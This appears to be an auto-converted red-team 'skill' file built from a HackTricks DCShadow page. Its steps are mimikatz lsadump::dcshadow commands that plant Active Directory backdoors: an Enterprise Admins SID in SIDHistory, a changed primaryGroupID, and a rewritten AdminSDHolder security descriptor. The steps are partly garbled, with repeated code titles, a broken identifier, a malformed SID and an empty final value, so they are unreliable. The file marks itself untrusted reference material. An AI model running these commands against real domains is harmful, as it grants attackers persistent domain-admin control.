---
id: challenge-dcshadow-86d8d1
name: DCShadow
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: misc
triggers: [dcshadow, general, unknown]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-83bee3ad8e7a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# DCShadow

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-83bee3ad8e7a.json` (`TECH-66551345402E2920`)
**Source validation:** `imported`

## When to use

- DCShadow
- general
- Unknown

## Steps

### 1. Using DCShadow to create backdoors

{% code title="Set Enterprise Admins in SIDHistory to a user" %} {% code title="Chage PrimaryGroupID (put user as member of Domain Administrators)" %} {% code title="Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)" %}

```bash
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

### 2. Using DCShadow to create backdoors (command 2)

{% code title="Set Enterprise Admins in SIDHistory to a user" %} {% code title="Chage PrimaryGroupID (put user as member of Domain Administrators)" %} {% code title="Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)" %}

```bash
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

### 3. Using DCShadow to create backdoors (command 3)

{% code title="Set Enterprise Admins in SIDHistory to a user" %} {% code title="Chage PrimaryGroupID (put user as member of Domain Administrators)" %} {% code title="Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)" %}

```bash
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.Objec tSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:
```

## Placeholders to review

`ACE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
